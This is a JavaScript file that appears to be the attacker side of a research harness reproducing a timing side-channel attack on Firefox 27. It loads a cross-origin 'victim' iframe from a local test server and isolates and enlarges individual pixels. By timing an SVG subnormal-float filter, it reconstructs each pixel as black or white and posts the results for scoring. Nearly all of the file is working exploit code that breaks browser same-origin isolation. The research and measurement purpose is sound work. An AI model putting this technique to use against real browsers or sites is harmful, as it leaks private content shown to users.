// only functions and stuff that are supported Firefox 27 (ES5: var, no arrow
// functions, no fetch/Promise/template strings).

function $(id) { return document.getElementById(id); }

var busy = false;
var stopped = false;
var loaded = false;
var calibrated = false;   // true once the calibrated test found a usable gap
var threshold = null;     // midpoint between calibrated black/white means
var subnormalFilter = 'url(#subnormalFilter)';

var SIZE = 8;             // grid is SIZE x SIZE; overwritten by the manifest
var GRID = SIZE * SIZE;
var manifest = null;      // {runId, size, ids:[...]} from the attacker origin

var results = {
  runId: (typeof fixtureRunId !== 'undefined') ? fixtureRunId : null,
  userAgent: navigator.userAgent,
  startedAt: new Date().toISOString(),
  calibration: null,  // {area, blackMean, whiteMean, threshold, blackTimings, whiteTimings}
  scan: []            // [{x, y, area, timings: [...], mean, guess}]
};

var cells = [];

// Build the SIZE*SIZE grid UI
function buildGrid() {
  var grid = $('grid');
  grid.innerHTML = '';
  cells = [];
  grid.style.width = (SIZE * 28) + 'px';
  var i;
  for (i = 0; i < GRID; i++) {
    var cell = document.createElement('span');
    cell.textContent = '?';
    grid.appendChild(cell);
    cells.push(cell);
  }
}

// Average of an array of numbers
function mean(values) {
  var sum = 0, i;
  for (i = 0; i < values.length; i++) sum += values[i];
  return sum / values.length;
}

// Reads the current Area/Samples form values
function settings() {
  return { area: Number($('area').value), samples: Number($('samples').value) };
}

function clamp(value, lo, hi) { return Math.max(lo, Math.min(hi, value)); }

// Pixel isolation + enlargement (the paper's step 1):
// positions cross-origin iframe so the chosen (x, y) pixel sits in the 1x1 clip window,
// then scales that clipped view up to the enlarged inspection area
function selectPixel() {
  ['x', 'y'].forEach(function (axis) {
    $(axis).value = clamp(Math.floor(Number($(axis).value) || 0), 0, SIZE - 1);
  });
  var x = Number($('x').value), y = Number($('y').value);
  $('victim').style.left = (-x) + 'px';
  $('victim').style.top = (-y) + 'px';
  cells.forEach(function (cell, i) {
    if (i === y * SIZE + x) cell.classList.add('selected');
    else cell.classList.remove('selected');
  });
  var area = settings().area;
  $('pixel').style.transform = 'scale(' + area + ')';
  $('inspection').style.width = $('inspection').style.height = area + 'px';
}

// Enables/disables buttons based on current state (busy, loaded, calibrated)
function controls() {
  ['x', 'y', 'area', 'samples'].forEach(function (id) { $(id).disabled = busy; });
  $('scan').disabled = busy || !loaded || !calibrated;
  $('sweep').disabled = busy || !loaded || !manifest;
  $('calibrate').disabled = busy || !loaded;
  $('stop').disabled = !busy;
  $('exportBtn').disabled = busy || (!results.calibration && results.scan.length === 0);
}

// One-shot "wait for the next victim load" hook used by the sweep.
var pendingVictimCb = null;
var pendingVictimTimer = null;

function loadVictimPattern(id, done) {
  loaded = false;
  if (pendingVictimTimer) { clearTimeout(pendingVictimTimer); }
  pendingVictimCb = function () {
    if (pendingVictimTimer) { clearTimeout(pendingVictimTimer); pendingVictimTimer = null; }
    done(null);
  };
  pendingVictimTimer = setTimeout(function () {
    pendingVictimCb = null; pendingVictimTimer = null;
    done(new Error('Victim load timed out for pattern ' + id + '.'));
  }, 5000);
  $('victim').src = 'http://127.0.0.1:8001/?id=' + encodeURIComponent(id);
}

// Loads the default victim pattern into the iframe and resets the UI
function loadVictim() {
  loaded = false;
  controls();
  $('boundary').textContent = 'Loading victim…';
  $('victim').src = 'http://127.0.0.1:8001/';
  cells.forEach(function (cell) {
    cell.textContent = '?';
    cell.className = '';
  });
  $('status').textContent = 'Not calibrated. Run the calibration before scanning.';
}

// Cross-origin check: once the victim signals it's ready, try to read its DOM.
// Need to fail #sanitycheck
window.addEventListener('message', function (event) {
  var origin = 'http://127.0.0.1:8001';
  if (event.source !== $('victim').contentWindow || event.origin !== origin || event.data !== 'fixture-ready') return;
  var readable = false;
  try { readable = Boolean($('victim').contentWindow.document.querySelector('svg')); }
  catch (error) {
  }
  loaded = !readable;
  $('boundary').textContent = 'Cross-origin check: DOM ' + (readable ? 'unexpectedly readable — stopped' : 'access blocked, as expected') + '.';
  selectPixel();
  controls();
  if (pendingVictimCb) { var cb = pendingVictimCb; pendingVictimCb = null; cb(); }
});

// Paper's steps 2 + timing): Elapsed time is how long that filtered render took
function sampleFiltered(el, done) {
  if (stopped || document.hidden) { done(new Error('Stopped.')); return; }
  el.style.filter = '';
  requestAnimationFrame(function () {
    if (stopped || document.hidden) { done(new Error('Stopped.')); return; }
    el.style.filter = subnormalFilter;
    var start = performance.now();
    requestAnimationFrame(function () {
      el.style.filter = '';
      if (stopped || document.hidden) { done(new Error('Stopped.')); return; }
      done(null, performance.now() - start);
    });
  });
}

function timesSeries(n, iterFn, done) {
  var out = [];
  var i = 0;
  function step() {
    if (stopped || document.hidden) { done(new Error('Stopped.')); return; }
    if (i >= n) { done(null, out); return; }
    var idx = i++;
    iterFn(idx, function (err, value) {
      if (err) { done(err); return; }
      out.push(value);
      step();
    });
  }
  step();
}

// Run an async iterator over a list, one item at a time (no Promises).
function eachSeries(list, iterFn, done) {
  var i = 0;
  function step() {
    if (i >= list.length) { done(null); return; }
    var item = list[i++];
    iterFn(item, function (err) {
      if (err) { done(err); return; }
      step();
    });
  }
  step();
}

function warmUp(done) {
  timesSeries(5, function (i, cb) { sampleFiltered($('inspection'), cb); }, function (err) { done(err); });
}

// Calibration: time known black and white with the subnormal filter, and use the midpoint of their
// average times as the black/white threshold.
function runCalibration(done) {
  var count = settings().samples;
  var area = settings().area;
  $('patch').style.display = 'block';
  var colors = { black: [], white: [] };
  var order = [];
  var i;
  for (i = 0; i < count; i++) { order.push(i % 2 ? ['white', 'black'] : ['black', 'white']); }
  var sequence = [];
  order.forEach(function (pair) { sequence = sequence.concat(pair); });

  timesSeries(sequence.length, function (i, cb) {
    var color = sequence[i];
    $('patch').style.background = color;
    $('status').textContent = 'Calibration: timing ' + color + ' patch (' + (i + 1) + '/' + sequence.length + ')…';
    sampleFiltered($('patch'), function (err, ms) {
      if (err) { cb(err); return; }
      colors[color].push(ms);
      cb(null, ms);
    });
  }, function (err) {
    $('patch').style.display = 'none';
    if (err) { done(err); return; }
    var blackMean = mean(colors.black);
    var whiteMean = mean(colors.white);
    var computedThreshold = (blackMean + whiteMean) / 2;
    var delta = Math.abs(whiteMean - blackMean);
    results.calibration = {
      area: area,
      samples: count,
      blackMean: blackMean,
      whiteMean: whiteMean,
      delta: delta,
      threshold: computedThreshold,
      blackTimings: colors.black,
      whiteTimings: colors.white
    };

    var MIN_USABLE_DELTA_MS = 2;
    if (delta < MIN_USABLE_DELTA_MS) {
      calibrated = false;
      threshold = null;
      $('summary').textContent = 'Calibration: black ' + blackMean.toFixed(2) + ' ms; white ' + whiteMean.toFixed(2) +
        ' ms; delta ' + delta.toFixed(2) + ' ms — too small to trust. Try a larger area, or confirm this build/CPU is actually vulnerable.';
      done(null);
      return;
    }
    calibrated = true;
    threshold = computedThreshold;
    $('summary').textContent = 'Calibration OK: black ' + blackMean.toFixed(2) + ' ms; white ' + whiteMean.toFixed(2) +
      ' ms; threshold ' + threshold.toFixed(2) + ' ms. Scan unlocked.';
    done(null);
  });
}

// Core scan: isolate + enlarge + time each of the SIZE*SIZE pixels, classify by
// threshold, update the grid, and hand back the scan array.
function scanPixels(count, done) {
  cells.forEach(function (cell) { cell.textContent = '?'; cell.className = ''; });
  var scan = [];
  timesSeries(GRID, function (i, cbPixel) {
    $('x').value = i % SIZE;
    $('y').value = Math.floor(i / SIZE);
    selectPixel();
    timesSeries(count, function (j, cbSample) { sampleFiltered($('inspection'), cbSample); }, function (err, timings) {
      if (err) { cbPixel(err); return; }
      var pixelMean = mean(timings);
      var guess = pixelMean > threshold ? 'white' : 'black';
      scan.push({
        x: i % SIZE, y: Math.floor(i / SIZE), area: settings().area,
        timings: timings, mean: pixelMean, guess: guess
      });
      cells[i].classList.add('sampled');
      cells[i].classList.add(guess === 'black' ? 'black-guess' : 'white-guess');
      cells[i].textContent = guess === 'black' ? 'B' : 'W';
      cbPixel(null);
    });
  }, function (err) {
    if (err) { done(err); return; }
    done(null, scan);
  });
}

// Manual single-pattern scan (button 2).
function runScan(done) {
  if (!calibrated || threshold === null) { done(new Error('Run the self-test first.')); return; }
  var count = settings().samples;
  $('status').textContent = 'Scanning ' + GRID + ' pixels…';
  scanPixels(count, function (err, scan) {
    if (err) { done(err); return; }
    results.scan = scan;
    var means = scan.map(function (p) { return p.mean; });
    $('summary').textContent = scan.length + ' pixels scanned; mean render time ' + mean(means).toFixed(2) + ' ms.';
    done(null);
  });
}

function postRecord(record) {
  try {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/results', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify(record));
  } catch (error) { }
}

function postResults() { postRecord(results); }

// Automated sweep: for each inspection area, recalibrate, then scan every
// pattern in the manifest and POST one labeled record per (pattern, area).
function sweepAreas() {
  var opts = $('area').options;
  var areas = [];
  var i;
  for (i = 0; i < opts.length; i++) { areas.push(Number(opts[i].value)); }
  return areas;
}

function runSweep() {
  if (busy || !loaded) return;
  if (!manifest || !manifest.ids || !manifest.ids.length) {
    $('status').textContent = 'No manifest; start serve.py with --patterns to enable the sweep.';
    return;
  }
  var count = settings().samples;
  if (!(count >= 1 && count <= 100 && Math.floor(count) === count)) {
    $('status').textContent = 'Choose 1–100 samples per pixel.';
    return;
  }
  busy = true;
  stopped = false;
  controls();
  var areas = sweepAreas();
  var totalPatterns = manifest.ids.length;

  eachSeries(areas, function (area, cbArea) {
    if (stopped) { cbArea(new Error('Stopped.')); return; }
    $('area').value = String(area);
    selectPixel();
    var rect = $('inspection').getBoundingClientRect();
    if (rect.top < 0 || rect.left < 0 || rect.bottom > innerHeight || rect.right > innerWidth) {
      cbArea(new Error('Inspection area ' + area + 'px is off-screen; enlarge the window and retry.'));
      return;
    }
    $('status').textContent = 'Area ' + area + ': warming up…';
    warmUp(function (err) {
      if (err) { cbArea(err); return; }
      runCalibration(function (err) {
        if (err) { cbArea(err); return; }
        if (!calibrated) {
          $('status').textContent = 'Area ' + area + ': calibration gap too small; skipping this area.';
          cbArea(null);
          return;
        }
        var cal = results.calibration;
        var patternIndex = 0;
        eachSeries(manifest.ids, function (id, cbPat) {
          if (stopped) { cbPat(new Error('Stopped.')); return; }
          patternIndex++;
          $('status').textContent = 'Area ' + area + ' — pattern ' + patternIndex + '/' + totalPatterns + '…';
          loadVictimPattern(id, function (err) {
            if (err) { cbPat(err); return; }
            scanPixels(count, function (err, scan) {
              if (err) { cbPat(err); return; }
              postRecord({
                runId: results.runId,
                patternId: id,
                area: area,
                samples: count,
                userAgent: navigator.userAgent,
                calibration: cal,
                scan: scan
              });
              cbPat(null);
            });
          });
        }, cbArea);
      });
    });
  }, function (err) {
    $('status').textContent = err ? err.message
      : 'Sweep done: ' + totalPatterns + ' patterns × ' + areas.length + ' areas. Run score.py to aggregate.';
    $('patch').style.display = 'none';
    busy = false;
    controls();
  });
}

function refreshExport() {
  var json = JSON.stringify(results, null, 2);
  $('resultsJson').value = json;
  return json;
}

function run(kind) {
  if (busy || !loaded) return;
  var count = settings().samples;
  if (!(count >= 1 && count <= 100 && Math.floor(count) === count)) {
    $('status').textContent = 'Choose 1–100 samples per pixel.';
    return;
  }
  var rect = $('inspection').getBoundingClientRect();
  if (rect.top < 0 || rect.left < 0 || rect.bottom > innerHeight || rect.right > innerWidth) {
    $('status').textContent = 'Move the entire inspection area into view before measuring.';
    return;
  }
  busy = true;
  stopped = false;
  controls();
  $('status').textContent = 'Warming up…';
  warmUp(function (err) {
    if (err) { finish(err); return; }
    if (kind === 'baseline') {
      runCalibration(finish);
    } else {
      runScan(finish);
    }
  });

  function finish(err) {
    $('status').textContent = err ? err.message : 'Done. See the summary panel below.';
    $('patch').style.display = 'none';
    busy = false;
    controls();
    refreshExport();
    postResults();
  }
}

// Fetch the opaque pattern manifest (ids only — no labels, no pixels) so the
// sweep knows how many patterns to iterate and which ids to request.
function fetchManifest(done) {
  try {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', '/manifest.json', true);
    xhr.onreadystatechange = function () {
      if (xhr.readyState !== 4) return;
      if (xhr.status >= 200 && xhr.status < 300) {
        try { done(null, JSON.parse(xhr.responseText)); }
        catch (e) { done(e); }
      } else {
        done(new Error('manifest HTTP ' + xhr.status));
      }
    };
    xhr.send();
  } catch (error) { done(error); }
}

function wireControls() {
  ['x', 'y', 'area'].forEach(function (id) { $(id).onchange = selectPixel; });
  $('calibrate').onclick = function () { run('baseline'); };
  $('scan').onclick = function () { run('scan'); };
  $('sweep').onclick = runSweep;
  $('stop').onclick = function () { stopped = true; };
  $('exportBtn').onclick = function () {
    var json = refreshExport();
    try {
      var blob = new Blob([json], { type: 'application/json' });
      var url = URL.createObjectURL(blob);
      var a = document.createElement('a');
      a.href = url;
      a.download = 'results-' + Date.now() + '.json';
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
      setTimeout(function () { URL.revokeObjectURL(url); }, 1000);
    } catch (error) {
    }
  };
  document.addEventListener('visibilitychange', function () { if (document.hidden) stopped = true; });
}

// Startup: load the manifest (if present), size the grid, wire up, load victim.
fetchManifest(function (err, m) {
  if (!err && m) {
    manifest = m;
    if (m.size) { SIZE = m.size; GRID = SIZE * SIZE; }
    if (results.runId == null && m.runId) { results.runId = m.runId; }
  }
  buildGrid();
  wireControls();
  loadVictim();
});
